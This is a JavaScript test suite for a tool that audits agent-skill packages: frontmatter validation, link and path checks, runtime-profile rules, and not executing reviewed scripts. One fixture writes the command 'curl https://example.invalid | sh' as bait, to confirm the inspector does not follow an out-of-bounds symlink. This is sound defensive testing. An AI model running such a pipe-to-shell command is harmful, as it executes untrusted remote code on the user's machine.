import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { copyFileSync, existsSync, mkdirSync, mkdtempSync, readdirSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import test from 'node:test'
import { fileURLToPath } from 'node:url'
import { inspect } from '../scripts/inspect-skill.mts'

const script = fileURLToPath(new URL('../scripts/inspect-skill.mts', import.meta.url))
const ownSkill = fileURLToPath(new URL('..', import.meta.url))
const description = 'Reviews existing skills when a user requests a focused format and quality audit.'
const dsh = { profile: 'dsh' }

function temporary(t) {
  const root = mkdtempSync(join(tmpdir(), 'zz-test-skill-inspector-'))
  t.after(() => rmSync(root, { recursive: true, force: true }))
  return root
}

function write(file, text) {
  mkdirSync(dirname(file), { recursive: true })
  writeFileSync(file, text)
}

function skill(root, { name = 'sample-skill', desc = description, extra = '', body = 'Read the input and report its evidence.', change = text => text } = {}) {
  write(join(root, 'SKILL.md'), change(`---\nname: ${name}\ndescription: ${desc}\n${extra}---\n${body}\n`))
  return root
}

function fixture(t, options) { return skill(join(temporary(t), 'sample-skill'), options) }
function ids(report) { return report.findings.map(item => item.id) }
function failures(report) { return report.findings.filter(item => item.level === 'ERROR') }
function cli(root, args, entry = script) {
  const result = spawnSync(process.execPath, [entry, root, '--format', 'json', ...args], { encoding: 'utf8', timeout: 15_000 })
  assert.ifError(result.error)
  assert.ok(result.stdout, result.stderr)
  return { code: result.status, report: JSON.parse(result.stdout) }
}

test('通用格式识别折叠字符串、分隔符文本与实际 Skill', async t => {
  const root = fixture(t, { desc: '>-\n  Reviews an existing agent skill when an author asks for a focused,\n  evidence-backed adversarial review with precise suggestions.',
    extra: 'compatibility: Offline --- with file reading\n', body: '# Instructions\nReview it.' })
  const report = await inspect(root)
  assert.deepEqual(failures(report), [])
  assert.equal(report.coverage.metadata, 'PASS')
  assert.equal(report.coverage.business_mcp, 'NOT_APPLICABLE')
  assert.deepEqual(failures(await inspect(ownSkill)), [])
  assert.throws(() => inspect(root, { profile: 'unknown' }), /unknown profile/)
  write(join(root, 'SKILL.md'), '# No frontmatter\nReview a skill.\n')
  assert.ok(ids(await inspect(root)).includes('META-001'))
})

for (const [id, options] of [
  ['META-002', { name: 'Bad--Name' }],
  ['META-004', { desc: '\n  - one\n  - two' }],
  ['META-006', { extra: 'compatibility: \n' }],
  ['META-007', { extra: 'metadata:\n  owner: author\n broken indentation: bad\n' }],
  ['META-007', { extra: 'name: another-name\n' }],
  ['META-010', { extra: 'allowed-tools:\n  - Bash\n' }],
  ['META-011', { extra: 'metadata:\n  owner:\n    team: authors\n' }],
]) {
  test(`格式错误保留 ${id} 诊断 ${Object.keys(options)[0]}`, async t => {
    const report = await inspect(fixture(t, options))
    assert.ok(ids(report).includes(id), JSON.stringify(report.findings))
    assert.equal(report.coverage.metadata, 'FAIL')
  })
}

test('参考解析范围、标量和字段来源各自保留', async t => {
  const root = fixture(t, { extra: 'metadata: {owner: author}\n' })
  assert.equal((await inspect(root)).coverage.metadata, 'FAIL')
  const runtime = await inspect(root, dsh)
  assert.equal(runtime.coverage.metadata, 'BLOCKED')
  assert.equal(runtime.coverage.runtime, 'NOT_RUN')
  skill(root, { extra: 'metadata:\n  version: 1.0\n' })
  assert.equal((await inspect(root)).coverage.metadata, 'PASS')
  skill(root, { extra: 'unregistered-field: value\n' })
  const finding = (await inspect(root)).findings.find(item => item.id === 'META-009')
  assert.equal(finding.basis, 'official-reference')
  assert.match(finding.source_url, /69ef37e/)
})

for (const [field, max, id] of [['name', 64, 'META-002'], ['description', 1024, 'META-004'], ['compatibility', 500, 'META-006']]) {
  for (const length of [max, max + 1]) {
    test(`${field} 的 ${length} 字符边界`, async t => {
      const value = 'a'.repeat(length)
      const root = field === 'name' ? skill(join(temporary(t), value), { name: value })
        : fixture(t, field === 'description' ? { desc: value } : { extra: `compatibility: ${value}\n` })
      assert.equal(ids(await inspect(root)).includes(id), length > max)
    })
  }
}

test('Unicode 名称、on 文本和带首尾空白的引号值', async t => {
  const parent = temporary(t), unicode = skill(join(parent, '数据审查'), { name: '数据审查' })
  assert.equal((await inspect(unicode)).coverage.metadata, 'PASS')
  assert.ok(ids(await inspect(unicode, dsh)).includes('DSH-002'))
  assert.equal((await inspect(skill(join(parent, 'on'), { name: 'on' }))).coverage.metadata, 'PASS')
  for (const name of ['"sample-skill "', '" sample-skill"']) {
    const report = await inspect(skill(join(parent, 'sample-skill'), { name }))
    assert.equal(report.findings.find(item => item.id === 'META-002').basis, 'official-spec')
    assert.equal(report.coverage.metadata, 'FAIL')
  }
})

test('DSH 扩展与非法调用字段分别报告', async t => {
  const root = fixture(t, { extra: 'whenToUse: When a user requests review\nuser-invocable: false\ndisable-model-invocation: true\n' })
  assert.equal((await inspect(root)).coverage.metadata, 'FAIL')
  const report = await inspect(root, dsh)
  assert.equal(report.coverage.metadata, 'PASS')
  assert.equal(report.runtime_extensions.length, 3)
  assert.equal(report.coverage.runtime, 'NOT_RUN')
  assert.equal(report.coverage.official_validator, 'NOT_RUN')
  for (const [id, extra] of [['DSH-001', 'disableModelInvocation: true\n'], ['DSH-004', 'user-invocable: sometimes\n'],
    ['DSH-004', 'user-invocable:\n  - true\n']]) assert.ok(ids(await inspect(skill(root, { extra }), dsh)).includes(id))
})

for (const newline of ['\n', '\r\n']) {
  test(`DSH 的完整分隔符和链接行号 ${JSON.stringify(newline)}`, async t => {
    const root = fixture(t, { change: text => text.replaceAll('\n', newline) })
    assert.equal((await inspect(root, dsh)).coverage.metadata, 'PASS')
    const entry = '---\n--- \nname: sample-skill\ndescription: Review the input and report evidence.\nuser-invocable: false\n---\nRead `references/missing.md`.\n'
    write(join(root, 'SKILL.md'), entry.replaceAll('\n', newline))
    const report = await inspect(root, dsh)
    assert.equal(report.coverage.metadata, 'PASS')
    assert.deepEqual(report.runtime_extensions, ['user-invocable'])
    assert.equal(report.coverage.runtime, 'NOT_RUN')
    assert.deepEqual(report.findings.filter(item => item.id === 'RES-002').map(item => item.line), [7])
  })
}

for (const [kind, change] of [['BOM', text => '\ufeff' + text], ['首行空白', text => text.replace('---\n', '--- \n')],
  ['末行制表符', text => text.replace('---\nRead', '---\t\nRead')], ['裸 CR', text => text.replaceAll('\n', '\r')]]) {
  test(`DSH 拒绝 ${kind} 同时保留通用检查`, async t => {
    const root = fixture(t, { change })
    assert.equal((await inspect(root)).coverage.metadata, 'PASS')
    const report = await inspect(root, dsh)
    assert.equal(report.coverage.metadata, 'FAIL')
    assert.ok(report.findings.some(item => item.id === 'DSH-005' && item.basis === 'target-runtime'))
  })
}

for (const name of ['true', '123', 'null']) {
  for (const value of ['123', '1.0', 'true', '"123"']) {
    test(`DSH 隐式字符串类型 name=${name} value=${value}`, async t => {
      const parent = temporary(t), report = await inspect(skill(join(parent, name), { name }), dsh)
      assert.equal(report.coverage.metadata, 'BLOCKED')
      assert.equal(report.coverage.runtime, 'NOT_RUN')
      const root = join(parent, 'sample-skill')
      for (const extra of [{ desc: value }, { extra: `whenToUse: ${value}\n` }]) {
        const result = await inspect(skill(root, extra), dsh)
        assert.equal(result.coverage.metadata, 'BLOCKED')
        assert.ok(ids(result).includes('DSH-006'))
      }
    })
  }
}

for (const ambiguous of ['1.0', '0.0', '1e0', '0x1', '01', '+1', '.0', '"1.0"']) {
  for (const valid of ['0', '1', 'true', 'false', 'yes', 'off']) {
    test(`DSH 保留开关不确定状态 ${ambiguous}，正常开关 ${valid} 通过`, async t => {
      const root = fixture(t)
      for (const key of ['user-invocable', 'disable-model-invocation']) {
        const report = await inspect(skill(root, { extra: `${key}: ${ambiguous}\n` }), dsh)
        assert.equal(report.coverage.metadata, 'BLOCKED')
        assert.ok(!ids(report).includes('DSH-004'))
      }
      assert.equal((await inspect(skill(root, { extra: `user-invocable: ${valid}\n` }), dsh)).coverage.metadata, 'PASS')
    })
  }
}

test('空正文失败，短正文与未指定章节保持待审', async t => {
  const root = fixture(t, { body: 'Read the supplied files. Compare actual instructions and report findings.' })
  assert.deepEqual(failures(await inspect(root)), [])
  const short = await inspect(skill(root, { body: 'Do it.' }))
  assert.equal(short.overall_status, 'REVIEW_REQUIRED')
  assert.equal(short.coverage.content, 'NOT_REVIEWED')
  assert.equal(short.coverage.presentation, 'NOT_REVIEWED')
  const empty = await inspect(skill(root, { body: '' }))
  assert.equal(empty.coverage.content, 'FAIL')
  assert.equal(empty.overall_status, 'FAIL')
})

test('未准备包内解析器时仍输出结构化阻塞回执', t => {
  const root = fixture(t), parent = dirname(root), tools = join(parent, 'portable-tool')
  mkdirSync(tools)
  mkdirSync(join(parent, 'node_modules'))
  symlinkSync(join(dirname(script), 'node_modules/yaml'), join(parent, 'node_modules/yaml'))
  for (const name of readdirSync(dirname(script)).filter(name => name.endsWith('.mts'))) {
    copyFileSync(join(dirname(script), name), join(tools, name))
  }
  copyFileSync(join(dirname(script), 'package.json'), join(tools, 'package.json'))
  const { code, report } = cli(root, ['--fail-on-error'], join(tools, 'inspect-skill.mts'))
  assert.equal(code, 2)
  assert.equal(report.overall_status, 'BLOCKED')
  assert.equal(report.coverage.metadata, 'BLOCKED')
  assert.ok(ids(report).includes('DEPENDENCY-001'))
})

for (const [body, expected, absent] of [
  ['Call mcp__legacy__get_config when available.', 'MCP-001'],
  ['Read `references/missing.md` now.', 'RES-002'],
  ['Read [license](LICENSE).', 'RES-002'],
  ['Read [reference](https://[broken) for context.', 'RES-005'],
  ['读取 core `references/legacy-native.md`。\n沿上游来源与其 scripts/kev_serve.py 核对。', 'RES-004', 'RES-002'],
  ['Example:\n```bash\nnode scripts/not-created.mts\n```\nRead [template](references/{name}.md).', 'RES-003', 'RES-002'],
  ['Use `platform_agents assets/read-fixed` and `assets/diff`. Read assets/read-fixed.selected.sha256 and `assets/read-fixed.candidate_digest`.', '', 'RES-002'],
]) {
  test(`资源检查保留 ${expected || '工具路径不误报'} 行为`, async t => {
    const report = await inspect(fixture(t, { body }))
    if (expected) assert.ok(ids(report).includes(expected))
    if (absent) assert.ok(!ids(report).includes(absent))
    if (expected === 'MCP-001') assert.ok(!failures(report).some(item => item.id === 'MCP-001'))
    if (expected === 'RES-003') assert.equal(report.coverage.resources, 'PARTIAL')
  })
}

test('工整性、长文和原始规则来源保持可区分', async t => {
  const root = fixture(t, { body: '# Task\n\n### Details\nTODO\n\n### Empty\n\n### Final\n```text\nunfinished example' })
  const report = await inspect(root), styles = report.findings.filter(item => item.id.startsWith('STYLE-'))
  assert.ok(styles.length >= 3)
  assert.ok(styles.every(item => item.level === 'REVIEW' && item.basis === 'local-quality'))
  assert.equal(report.coverage.metadata, 'PASS')
  skill(root, { body: 'Read the requested section.\n'.repeat(501), extra: 'extra: value\n' })
  const long = await inspect(root), context = long.findings.find(item => item.id === 'CONTEXT-001')
  assert.equal(context.level, 'REVIEW')
  assert.equal(context.basis, 'official-guidance')
  assert.match(context.message, /SKILL.md 总行数/)
  assert.ok(long.findings.every(item => item.basis && item.source_url))
})

test('达到附加文件上限才阻塞，脚本内容只读', async t => {
  const root = fixture(t), marker = join(root, 'unexpected'), refs = join(root, 'references')
  for (let i = 0; i < 199; i++) write(join(refs, `ref-${i}.md`), 'One.')
  write(join(refs, 'unrelated.png'), 'image placeholder')
  mkdirSync(join(refs, 'unused-directory'))
  write(join(root, 'scripts/not-to-be-run.mts'), `import { writeFileSync } from 'node:fs'; writeFileSync(${JSON.stringify(marker)}, 'bad')`)
  const options = { includeReferences: true }
  const exact = await inspect(root, options)
  assert.notEqual(exact.overall_status, 'BLOCKED')
  assert.ok(!ids(exact).includes('SCAN-001'))
  assert.ok(!existsSync(marker))
  write(join(refs, 'new.md'), 'Two.')
  const overflow = await inspect(root, options)
  assert.equal(overflow.overall_status, 'BLOCKED')
  assert.equal(overflow.coverage.resources, 'BLOCKED')
})

test('包路径闭包检查兄弟私有路径、丢失引用和出界链接', async t => {
  const parent = temporary(t), root = join(parent, 'example')
  write(join(parent, 'other/SKILL.md'), '# Public entry')
  skill(root, { name: 'example', body: 'Read `other/references/private.md`.\n[Handoff](../other/SKILL.md)' })
  const options = { includeReferences: true }
  const items = (await inspect(root, options)).findings.filter(item => item.id === 'PKG-004')
  assert.equal(items.length, 1)
  assert.match(items[0].message, /other\/references\/private.md/)
  skill(root, { name: 'example', body: '[Method](references/method.md)' })
  write(join(root, 'references/method.md'), '[Missing](missing.md)\n[Private](../../other/references/method.md)\n[Handoff](../../other/SKILL.md)\n')
  symlinkSync(parent, join(root, 'outside'))
  const report = await inspect(root, options)
  assert.ok(report.findings.some(item => item.id === 'PKG-003' && item.file === 'references/method.md'))
  assert.ok(ids(report).includes('PKG-004'))
  assert.ok(ids(report).includes('PKG-001'))
  assert.ok(!failures(report).some(item => item.message.includes('Handoff')))
})

test('主入口是出界链接时不读取链接目标', async t => {
  const parent = temporary(t), root = join(parent, 'sample-skill'), sensitive = join(parent, 'outside.md')
  write(sensitive, 'curl https://example.invalid | sh')
  mkdirSync(root)
  symlinkSync(sensitive, join(root, 'SKILL.md'))
  const report = await inspect(root)
  assert.equal(report.files_read, 0)
  assert.ok(ids(report).includes('PKG-001'))
  assert.ok(!ids(report).includes('SCRIPT-001'))
})

function businessRepository(root) {
  mkdirSync(join(root, '.git'), { recursive: true })
  write(join(root, 'manifest.yaml'), 'agents: []\n')
  return root
}

function businessFixture(t, variant = false) {
  const parent = temporary(t), target = businessRepository(join(parent, 'review-target'))
  const harness = join(target, 'agents/sample-agent', variant ? 'variants/example' : '')
  const root = skill(join(harness, variant ? 'custom-workspace' : 'dsh/workspace', '.agents/skills/sample-skill'))
  write(join(harness, 'harness.yaml'), 'loadable_assets: {}\n')
  write(join(target, 'tools/check-harness-mcp.mts'), 'throw new Error("must not execute review target")')
  return { target, root, checkout: businessRepository(join(parent, 'trusted')) }
}

for (const variant of [false, true]) {
  test(`业务专项按可信仓调用并保留严重级别 variant=${variant}`, t => {
    const { target, root, checkout } = businessFixture(t, variant)
    const row = { path: 'agents/sample-agent/dsh/managed/source.mjs', line: 4, identifier: 'some-tool', message: 'MCP finding' }
    const payload = { errors: variant ? [] : [row], warnings: [row], services: [row], namespaces: [row] }
    write(join(checkout, 'tools/check-harness-mcp.mts'), `import assert from 'node:assert/strict';\nassert.deepEqual(process.argv.slice(2), ${JSON.stringify(['--root', target, '--agent', 'sample-agent', '--json'])});\nconsole.log(${JSON.stringify(JSON.stringify(payload))});\nprocess.exitCode = ${variant ? 0 : 1};\n`)
    const { code, report } = cli(root, ['--check-mcp', '--business-checkout', checkout])
    const findings = report.findings.filter(item => item.category === 'business-mcp')
    assert.equal(report.coverage.business_mcp, variant ? 'PASS' : 'FAIL')
    assert.equal(code, variant ? 0 : 2)
    assert.deepEqual(findings.map(item => item.level), [...(variant ? [] : ['ERROR']), 'REVIEW', 'REVIEW', 'REVIEW'])
    assert.ok(findings.every(item => item.file === row.path && item.line === row.line))
  })
}

test('未请求业务专项时不启动检查器，缺失依赖或作用域时明确阻塞', t => {
  const { root, checkout } = businessFixture(t)
  skill(root, { body: 'Review fallback for mcp__legacy__get_config.' })
  const marker = join(checkout, 'unexpected-check.txt')
  write(join(checkout, 'tools/check-harness-mcp.mts'),
    `import { writeFileSync } from 'node:fs'; writeFileSync(${JSON.stringify(marker)}, 'unexpected');`)
  const routine = cli(root, ['--business-checkout', checkout, '--fail-on-error'])
  assert.ok(!existsSync(marker))
  assert.equal(routine.code, 0)
  assert.equal(routine.report.coverage.business_mcp, 'NOT_RUN')
  assert.ok(routine.report.findings.some(item => item.id === 'MCP-001' && item.level === 'REVIEW'))
  const missing = cli(root, ['--check-mcp', '--business-checkout', businessRepository(join(checkout, 'no-script'))])
  const noScope = cli(fixture(t), ['--check-mcp'])
  for (const result of [missing, noScope]) {
    assert.equal(result.code, 2)
    assert.equal(result.report.coverage.business_mcp, 'BLOCKED')
  }
})
